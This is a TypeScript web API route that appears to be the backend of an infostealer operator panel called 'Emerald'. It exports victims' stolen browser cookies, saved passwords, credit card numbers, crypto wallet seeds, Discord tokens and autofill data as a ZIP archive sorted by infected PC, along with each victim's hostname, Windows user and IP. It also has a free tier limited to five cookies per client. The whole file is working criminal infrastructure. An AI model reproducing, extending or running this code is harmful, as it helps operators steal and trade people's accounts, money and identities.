import JSZip from "jszip";
import { apiUser, unauthorized } from "@/lib/api";
import { db } from "@/lib/db";
import { isMasked } from "@/lib/visibility";
import { operatorId } from "@/lib/operator";
import { cookieLine } from "@/lib/cookie-format";

export const dynamic = "force-dynamic";

/**
 * Full archive in the exact sample layout (cookies_export_<timestamp>.zip):
 *
 *   summary.txt
 *   <PC>_<hash>/machine.txt
 *   <PC>_<hash>/Cookies/<Browser>_<Profile>.txt      Netscape
 *   <PC>_<hash>/Passwords.txt                         url \t user \t pass
 *   <PC>_<hash>/Autofills.txt                         field \t value
 *   <PC>_<hash>/hits.txt                              one JSON object per line
 *   <PC>_<hash>/Cards.txt / Wallets.txt / Discord.txt / Keywords.txt  (only when captured)
 *
 * One folder per physical PC: every install of that hostname collapses into the same folder and
 * the same files. `?session=`, `?host=` and `?q=` narrow the export; masked tenants only get the
 * Cookies folder (five newest per client).
 */
const FOLDERS: Record<string, string> = {
  cookies: "Cookies",
  passwords: "Passwords",
  discord: "Discord",
  wallets: "Wallets",
  creditcards: "Cards",
  autofills: "Autofills",
  keywords: "Keywords",
};

const HEADERS: Record<string, string> = {
  passwords: "# url\tusername\tpassword",
  creditcards: "# number\tholder\texpiry\tbrand",
  discord: "# username\ttoken",
  wallets: "# wallet\tsecret",
  autofills: "name\tvalue",
};

const SUMMARY_HEADERS: Record<string, string> = {
  passwords: "passwords",
  creditcards: "cards",
  discord: "discord",
  wallets: "wallets",
  autofills: "autofills",
  keywords: "keywords",
};

const ORDER = ["cookies", "passwords", "autofills", "hits", "creditcards", "wallets", "discord", "keywords"];

function fileLine(category: string, d: Record<string, unknown>) {
  switch (category) {
    case "passwords":
      return `${d.url ?? ""}\t${d.username ?? ""}\t${d.password ?? ""}`;
    case "discord":
      return `${d.username ?? ""}\t${d.token ?? d.value ?? ""}`;
    case "wallets":
      return `${d.wallet ?? "wallet"}\t${d.seed ?? d.value ?? d.vault ?? ""}`;
    case "creditcards":
      return `${d.number ?? ""}\t${d.holder ?? ""}\t${d.expiry ?? ""}\t${d.brand ?? ""}`;
    case "autofills": {
      const name = String(d.field ?? d.name ?? "autofill");
      const value = String(d.value ?? "");
      return `${name}\t${value}`;
    }
    case "keywords":
      return `${d.keyword ?? d.value ?? ""}\t${d.file ?? d.path ?? ""}`;
    default:
      return JSON.stringify(d);
  }
}

function safe(value: string) {
  return value.replace(/[^\w.-]+/g, "_").slice(0, 48) || "unknown";
}

/** Deterministic short folder hash so the same PC always maps to the same folder. */
function shortHash(input: string) {
  let h = 2166136261;
  for (let i = 0; i < input.length; i++) {
    h ^= input.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  return (h >>> 0).toString(16).padStart(8, "0").slice(0, 8);
}

function hostKey(hostname: string) {
  return hostname.trim().toLowerCase() || "unknown";
}

export async function GET(req: Request) {
  const user = await apiUser();
  if (!user) return unauthorized();
  const masked = isMasked(user);
  const ownerId = await operatorId();
  const params = new URL(req.url).searchParams;
  const sessionId = params.get("session") || "";
  const hostParam = (params.get("host") || "").trim().toLowerCase();
  const q = (params.get("q") || "").trim().toLowerCase().slice(0, 60);
  const stamp = new Date().toISOString().slice(0, 16).replace(/[:T]/g, "-");

  const allSessions = await db.session.findMany({
    where: { ownerId },
    select: { id: true, hostname: true, user: true, ip: true, clientId: true, os: true },
    orderBy: { lastSeen: "desc" },
  });
  // Group the installs per physical PC; the newest session is the representative.
  const hostOf = new Map(allSessions.map((s) => [s.id, hostKey(s.hostname)]));
  const primaryByHost = new Map<string, (typeof allSessions)[number]>();
  for (const s of allSessions) if (!primaryByHost.has(hostKey(s.hostname))) primaryByHost.set(hostKey(s.hostname), s);

  const selectedIds = sessionId
    ? allSessions.filter((s) => s.id === sessionId).map((s) => s.id)
    : hostParam
      ? allSessions.filter((s) => hostKey(s.hostname) === hostParam).map((s) => s.id)
      : allSessions.map((s) => s.id);

  const rows = await db.logEntry.findMany({
    where: {
      ownerId,
      ...(selectedIds.length ? { sessionId: { in: selectedIds } } : {}),
      ...(masked ? { category: "cookies" } : {}),
      ...(q
        ? {
            OR: [
              { data: { path: ["domain"], string_contains: q } },
              { data: { path: ["url"], string_contains: q } },
              { data: { path: ["username"], string_contains: q } },
              { data: { path: ["field"], string_contains: q } },
            ],
          }
        : {}),
    },
    include: { session: { select: { id: true, hostname: true, user: true, ip: true, clientId: true, os: true } } },
    orderBy: { createdAt: "desc" },
    take: masked ? 4000 : 200000,
  });

  // One folder per PC (hostname), hash stable from the hostname.
  const folders = new Map<string, string>(); // hostKey -> folder name
  const folderOf = (s: { hostname: string }) => {
    const key = hostKey(s.hostname);
    let folder = folders.get(key);
    if (!folder) {
      folder = `${safe(s.hostname)}_${shortHash(key)}`;
      folders.set(key, folder);
    }
    return folder;
  };

  const cookies = new Map<string, string[]>();
  const files = new Map<string, string[]>();
  const counts = new Map<string, Record<string, number>>(); // folder -> category -> count
  const perSession = new Map<string, number>();
  const seenCookie = new Set<string>();
  const bump = (folder: string, category: string, n = 1) => {
    const entry = counts.get(folder) ?? {};
    entry[category] = (entry[category] ?? 0) + n;
    counts.set(folder, entry);
  };

  for (const row of rows) {
    const d = row.data as Record<string, unknown>;
    const s = row.session;
    const folder = folderOf(s);

    if (row.category === "cookies") {
      if (masked && (perSession.get(s.id) ?? 0) >= 5) continue;
      perSession.set(s.id, (perSession.get(s.id) ?? 0) + 1);

      const browser = safe(String(d.browser ?? "browser"));
      const profile = safe(String(d.profile ?? "default"));
      const path = `${folder}/${FOLDERS.cookies}/${browser}_${profile}.txt`;
      const dedupe = `${path}|${String(d.domain ?? "")}|${String(d.name ?? "")}|${String(d.path ?? "/")}`.toLowerCase();
      if (seenCookie.has(dedupe)) continue;
      seenCookie.add(dedupe);

      const lines = cookies.get(path) ?? [];
      lines.push(
        cookieLine({
          domain: String(d.domain ?? ""),
          name: String(d.name ?? ""),
          value: String(d.value ?? ""),
          path: String(d.path ?? "/"),
          secure: d.secure !== false,
          httpOnly: Boolean(d.httpOnly),
          expires: (d.expires as number) ?? 0,
        }),
      );
      cookies.set(path, lines);
      bump(folder, "cookies");
      continue;
    }

    if (row.category === "hits") {
      // hits.txt = raw JSON per line, like the sample.
      const path = `${folder}/hits.txt`;
      const lines = files.get(path) ?? [];
      lines.push(JSON.stringify(d));
      files.set(path, lines);
      bump(folder, "hits");
      continue;
    }

    const path = `${folder}/${FOLDERS[row.category] ?? row.category}.txt`;
    const lines = files.get(path) ?? [];
    if (lines.length === 0 && HEADERS[row.category]) lines.push(HEADERS[row.category]);
    lines.push(fileLine(row.category, d));
    files.set(path, lines);
    bump(folder, row.category);
  }

  // Include empty machines too (a PC that only reported a connect event still gets a folder).
  const machines = new Map<string, string>();
  for (const host of new Set([...selectedIds.map((id) => hostOf.get(id) ?? ""), ...folders.keys()])) {
    if (!host) continue;
    const s = primaryByHost.get(host);
    if (!s) continue;
    const folder = folderOf(s);
    machines.set(
      folder,
      [
        `hostname: ${s.hostname}`,
        `windows_user: ${s.user}`,
        `ip: ${s.ip}`,
        `os: ${s.os}`,
        `client_id: ${s.clientId}`,
      ].join("\n"),
    );
  }

  // summary.txt: same shape as the sample (# header, blank line, tab-separated table).
  const categoryCols = ORDER.filter((c) => c !== "cookies" && c !== "hits" && categoryColsPresent(counts, c));
  const summary: string[] = [
    "# Emerald export",
    `# generated ${new Date().toISOString()}`,
    masked ? "# free account – newest five cookies per client" : "# operator archive",
    "",
    ["hostname", "user", "ip", "cookies", ...categoryCols].join("\t"),
  ];
  for (const [folder, machine] of machines) {
    const host = machine.split("\n")[0].replace("hostname: ", "").trim();
    const rep = primaryByHost.get(hostKey(host));
    const c = counts.get(folder) ?? {};
    summary.push(
      [
        host,
        rep?.user ?? "",
        rep?.ip ?? "",
        c.cookies ?? 0,
        ...categoryCols.map((col) => c[col] ?? 0),
      ].join("\t"),
    );
  }

  const zip = new JSZip();
  for (const [path, lines] of cookies) {
    zip.file(path, ["# Netscape HTTP Cookie File", ...lines, ""].join("\n"));
  }
  for (const [path, lines] of files) zip.file(path, [...lines, ""].join("\n"));
  for (const [path, body] of machines) zip.file(`${path}/machine.txt`, body);
  if (!masked) zip.file("summary.txt", summary.join("\n") + "\n");

  const buffer = await zip.generateAsync({ type: "nodebuffer", compression: "DEFLATE" });
  return new Response(buffer as unknown as BodyInit, {
    headers: {
      "content-type": "application/zip",
      "content-disposition": `attachment; filename="cookies_export_${stamp}.zip"`,
      "cache-control": "no-store",
    },
  });
}

/** True when at least one machine has rows for that category (keeps summary columns clean). */
function categoryColsPresent(counts: Map<string, Record<string, number>>, category: string) {
  for (const entry of counts.values()) if ((entry[category] ?? 0) > 0) return true;
  return false;
}

void SUMMARY_HEADERS;
